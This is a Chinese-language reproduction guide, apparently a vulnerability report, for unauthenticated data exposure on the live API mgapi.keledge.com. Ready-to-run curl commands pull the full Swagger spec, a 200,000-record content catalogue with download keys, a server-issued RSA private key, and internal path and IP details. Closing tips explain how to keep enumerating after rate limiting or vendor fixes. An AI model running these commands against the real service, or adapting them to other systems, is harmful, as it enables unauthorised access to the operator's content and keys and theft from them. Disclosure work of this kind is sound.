# 可知数字内容接口 mgapi.keledge.com Swagger 全量暴露 + 核心接口非预期

## 前置条件
- 无需任何账号 / 登录态 / Token / Cookie / 签名，直连 https://mgapi.keledge.com 即可。
- 本机有 HTTP(S) 代理时注意代理可能改写回包或换出口 IP；必要时 --resolve mgapi.keledge.com:443:220.181.178.12 并禁本地代理。

## 复现步骤

### 1) Swagger 全量接口文档公开暴露（入口）
```bash
curl -sk https://mgapi.keledge.com/swagger/v1/swagger.json -o swagger.json
# 或浏览器打开 https://mgapi.keledge.com/swagger/index.html
```
判据：9.2MB OpenAPI JSON，info.title=数字内容接口、version=1.2.20129，共 598 个路径。全量 API 面一次性拿全，直接用于后续非预期接口枚举。

### 2) 首页泄露 Windows 绝对路径与服务器信息
```bash
curl -sk https://mgapi.keledge.com/
```
判据：HTTP 200，body 形如
```json
{"Message":"欢迎访问wuhang系统，您的IP：...","StoreDirectory":"D:\\wuhan\\wuhangligong\\wwwroot"}
```
泄露部署绝对路径 + 系统命名，可用于后续路径穿越 / 文件写入的落点定位。

### 3) 非预期返回 20.3 万条内容目录（书名/ISBN/出版社/文件 ExternalId）
```bash
curl -sk -X POST 'https://mgapi.keledge.com/Content/Search' -d 'Ps=1&Cp=1'
```
判据：HTTP 200，body 含 "Success":true,"Code":200，Data.RecordCount=203106，
ItemList 每项含 Title/Publisher/Isbn/DataFiles[].FileName/DataFiles[].ExternalId，如：
```json
{"Title":"五次治运言论集","Isbn":"104285","DataFiles":[{"FileName":"五次治运言论集.pdf","ExternalId":"P00158-01-17100535-Pdf"}]}
```
ExternalId 可直接作为后续内容分发 / 下载接口的遍历键。

### 4) 非预期返回 RSA 私钥
```bash
curl -sk https://mgapi.keledge.com/Content/RsaCreate
```
判据：HTTP 200，body 含：
```json
{"Data":{"PublicKeyPemStr":"-----BEGIN PUBLIC KEY-----","PrivateKeyPemStr":"-----BEGIN RSA PRIVATE KEY-----"}}
```
完整 RSA 私钥原样返回，可解同一套密钥体系下的加密数据 / 伪造签名。

### 5) 泄露服务器内网 IP
```bash
curl -sk 'https://mgapi.keledge.com/Wechat/GetJsapiTicket?url=https://test.com'
```
判据：HTTP 200，回显含 "invalid ip 220.181.178.2 not in whitelist"（错误码 40164），服务端把自己内网出口 IP 220.181.178.2 直接回显，用于内网拓扑判定。

## 失败常见原因
- 回包被本地代理改写（拿到代理错误页）→ 关代理或 --noproxy '*' / --resolve 直连源站 IP。
- Content/Search 若被限流或参数校验加强，Ps/Cp 换成 1/1 最小分页再试。
- 部分接口若开始要求签名，说明厂商已修补；回退到 Swagger 里其它仍无鉴权的端点继续枚举。